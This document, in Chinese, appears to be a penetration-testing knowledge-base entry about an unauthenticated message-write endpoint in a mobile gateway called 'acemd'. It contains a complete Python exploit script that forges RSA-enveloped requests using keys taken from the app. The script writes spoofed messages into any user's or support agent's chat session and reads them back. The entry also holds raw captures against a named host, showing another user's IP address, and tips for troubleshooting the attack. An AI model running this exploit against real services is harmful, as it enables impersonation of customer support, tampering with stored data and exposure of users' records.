# acemd 移动网关 /<NS>/service/message/tourists/send 零鉴权匿名持久化写入

## 结论

移动网关的 REST 通道只做「信封解密」这一道门，不做任何身份校验。客户端在信封 `params` 里自报
`uidFrom` / `uidTo` / `content`，服务端原样写入生产客服消息表并分配持久 id，随后 `history`
接口可回读。=> 匿名向任意用户/坐席会话注入伪造消息（数据篡改 + 冒充客服）。

与同实例的 `acemd-sockjs-stomp-topic-wildcard-anon-subscribe-and-send`（kb 39629）是**两条独立写通道**：
那条是 STOMP 总线 SEND（瞬态、需订阅方能旁听），本条是 REST 直写数据库（持久、带服务端 id、可被
history 回读）。打这个目标时两条都值得各测一次。

## 信封格式（RSA-1024 PKCS#1 v1.5，117 字节分块）

请求体 = base64( 对 JSON 明文按 117B 分块做 RSA-PKCS1v1.5 加密后拼接 )

请求头：

```
Content-Type: application/json
encrypt_version: 1.0.0
encrypt_router: /<NS>/service/message/tourists/send   # 与 body 内 path 一致
reqid: <32位大写hex>
```

明文 JSON：

```json
{
  "method": "POST",
  "path": "/<NS>/service/message/tourists/send",
  "contentType": "application/json",
  "timestamp": 1795077534012,
  "uid": "",
  "platform": "android",
  "token": "",
  "reqid": "<同头里的 reqid>",
  "requestId": "<同头里的 reqid>",
  "params": {
    "uidFrom": "ARTEX17317",
    "uidTo": "NO.001",
    "content": "ARTEX17317_W1",
    "contentType": "TEXT",
    "messageType": "NORMAL_CHAT"
  }
}
```

响应体同样是 base64(RSA 分块密文)（部分路径是 URL-encode 过的 JSON），用 APK 里的
`api_private.pem` 分块解密后即得 `{"code":200,...}`。注意 `uid`/`token` 留空即可，不需要任何凭据。

## 复现脚本（自包含）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
acemd 移动网关：/<NS>/service/message/tourists/send 零鉴权匿名写入 + history 回读
用法:
  python3 acemd_msg_tourists_send_unauth.py --host http://<gw> --ns RjPipQorUP \
      --pub api_public.pem --priv api_private.pem \
      --uid-from ARTEXMARK --uid-to NO.001 --content ARTEXMARK_W1
前置: 从官方 APK assets/flutter_assets/assets/encrypt/ 取 api_public.pem / api_private.pem (公开文件)
"""
import argparse, base64, json, os, sys, time, uuid, urllib.parse
for k in ("http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY", "all_proxy", "ALL_PROXY"):
    os.environ.pop(k, None)                     # 必须直连，代理页会导致假 200/假 404
import requests, urllib3
urllib3.disable_warnings()
from Crypto.Cipher import PKCS1_v1_5
from Crypto.PublicKey import RSA

A = argparse.ArgumentParser()
A.add_argument("--host", required=True)
A.add_argument("--ns", required=True, help="10 位随机命名空间，如 RjPipQorUP")
A.add_argument("--pub", required=True); A.add_argument("--priv", required=True)
A.add_argument("--uid-from", default="ARTEXMARK")
A.add_argument("--uid-to", default="NO.001", help="目标会话对端；只填自控/客服公共账号")
A.add_argument("--content", default="ARTEXMARK_%d" % int(time.time()))
a = A.parse_args()

PUB = RSA.import_key(open(a.pub, "rb").read())
PRIV = RSA.import_key(open(a.priv, "rb").read())
BLK = PUB.size_in_bits() // 8 - 11          # 1024bit -> 117

def enc(pt: bytes) -> bytes:
    c = PKCS1_v1_5.new(PUB)
    return b"".join(c.encrypt(pt[i:i + BLK]) for i in range(0, len(pt), BLK))

def dec(ct: bytes) -> str:
    d = PKCS1_v1_5.new(PRIV); n = PRIV.size_in_bits() // 8; out = b""
    for i in range(0, len(ct) - n + 1, n):
        out += d.decrypt(ct[i:i + n], b"")
    return out.decode("utf-8", "replace")

def call(path, params, method="POST"):
    rid = uuid.uuid4().hex.upper()
    payload = {"method": method, "path": path, "contentType": "application/json",
               "timestamp": int(time.time() * 1000), "uid": "", "platform": "android",
               "token": "", "reqid": rid, "requestId": rid, "params": params}
    body = base64.b64encode(enc(json.dumps(payload, separators=(",", ":")).encode())).decode()
    h = {"Content-Type": "application/json", "encrypt_version": "1.0.0",
         "encrypt_router": path, "reqid": rid,
         "User-Agent": "Mozilla/5.0 (Linux; Android 12)"}
    r = requests.post(a.host + path, data=body.encode(), headers=h, timeout=25, verify=False)
    txt = r.text.strip()
    try:
        raw = base64.b64decode(txt)
        if len(raw) >= 128 and len(raw) % 128 == 0:
            txt = dec(raw)
    except Exception:
        pass
    try:
        txt = urllib.parse.unquote(txt)
        return r.status_code, json.loads(txt)
    except Exception:
        return r.status_code, txt[:300]

def main():
    base = "/%s/service/message/tourists" % a.ns
    # 0) 正控：证明信封链路通（只读）
    print("[0] policy:", call("/%s/policy/getPolicyByType/4" % a.ns, {}, "GET"))
    time.sleep(2)
    # 1) 零凭证写入
    st, b = call(base + "/send", {"uidFrom": a.uid_from, "uidTo": a.uid_to,
                                  "content": a.content, "contentType": "TEXT",
                                  "messageType": "NORMAL_CHAT"})
    print("[1] SEND ->", st, json.dumps(b, ensure_ascii=False)[:400])
    time.sleep(3.5)
    # 2) 同命名空间对照：这些路径必须 404，否则说明网关兜底
    for p in ("save", "add", "reply", "write"):
        s, t = call(base + "/" + p, {"uidFrom": a.uid_from, "uidTo": a.uid_to, "content": a.content})
        print("[2] /%s -> %s %s" % (p, s, str(t)[:120]))
        time.sleep(2)
    # 3) 回读：以 uidTo 作为 uidFrom 拉该会话
    st, b = call(base + "/history", {"uidFrom": a.uid_to, "pageNum": 1, "pageSize": 10})
    print("[3] HISTORY total=%s" % (b.get("totalCount") if isinstance(b, dict) else "?"))
    if isinstance(b, dict):
        for row in (b.get("data") or []):
            if a.content in str(row.get("content", "")):
                print("    PERSISTED:", json.dumps(row, ensure_ascii=False)[:600])

if __name__ == "__main__":
    main()
```

## 实测原始报文（脱敏后）

```
POST http://acemd.vadkm2am94map.com/RjPipQorUP/service/message/tourists/send
Content-Type: application/json
encrypt_version: 1.0.0
encrypt_router: /RjPipQorUP/service/message/tourists/send
reqid: <32HEX>
（无 Authorization / Cookie）

<base64(RSA117B( {"method":"POST","path":"/RjPipQorUP/service/message/tourists/send",
 "params":{"uidFrom":"ARTEX17317","uidTo":"NO.001","content":"ARTEX17317_W1",
 "contentType":"TEXT","messageType":"NORMAL_CHAT"}, ...} ))>

--- 200
{"code":200,"data":{"uid":"<uuid>","datetime":"1795077534012","name":"游客",
 "dateString":"2026-11-19 16:38:54"},"message":"发送成功"}

POST http://acemd.vadkm2am94map.com/RjPipQorUP/service/message/tourists/history
params={"uidFrom":"NO.001","pageNum":1,"pageSize":5}
--- 200 totalCount=1187，data[0]:
{"id":"6afeb59e58bf804911b4c1fe","uid":"<uuid>","uidTo":"NO.001","uidFrom":"ARTEX17317",
 "nameFrom":"游客","messageType":"NORMAL_CHAT","contentType":"TEXT",
 "datetime":"1795077534012","read":false,"userType":"TOURISTS",
 "dateString":"2026-11-19 16:38:54","content":"ARTEX17317_W1",
 "ip":"213.165.37.239","area":"沙特阿拉伯|..."}
```

## 判据 / 证伪

成立（四条同时满足）：
1. 正控只读接口（`/<NS>/policy/getPolicyByType/4`）带信封返回 200 业务 JSON → 信封链路可用；
2. send 无任何凭据返回 200 + `"发送成功"` + `data.uid`；
3. 同 NS 的 `save/add/reply/write` 返回 404（证明 send 是真实唯一写入口，不是网关无条件 200）；
4. history 能回读到同一 marker，且行内带服务端分配的 `id` 与记录的 `ip`、`read:false`。

证伪：send 返回 401/404；history 回读不到 marker；或回读行里 `uidFrom`/`uidTo` 被服务端改写为
我方不可控值。

## 常见失败原因

- **信封假阳性**：忘记设置 `encrypt_version` / `encrypt_router` 头，或 `encrypt_router` 与 body
  `path` 不一致 → 426「Please upgrade to encrypted requests」或 500 解密异常。
- **分块长度错**：按 128 字节切明文（那是 RSA-2048）；本网关是 1024bit，必须 117 字节。
- **响应没解**：返回体是 base64 RSA 分块密文，不拿 `api_private.pem` 解就直接看会以为失败。
- **命名空间错**：`/RjPipQorUP` 这类 10 位串随环境不同，猜错一律 404。
- **代理污染**：本机 TUN/系统代理会把 404 变成代理页 200（或反之），务必先 `--noproxy '*'` 对照。
- **同族不同构建**：KDpay/HDPay 系 H5 走的是 `encrypt-key + AES-256-ECB` 信封，套错格式会拿到
  426；这条（Flutter/APK `encrypt_version` 三头 + RSA 117B 分块）才是 acemd 移动 REST 通道。

## 影响与操作边界

`uidTo` 完全由客户端指定，等价于可把消息写进任意目标用户/坐席的会话记录（可配合 `fileUrlList`、
`contentType`、`messageType` 投递富文本/系统通知样式，进一步冒充平台客服）。验证时只向自控标识或
客服公共账号（如 NO.001）投递唯一 marker，禁止向真实用户会话写业务话术。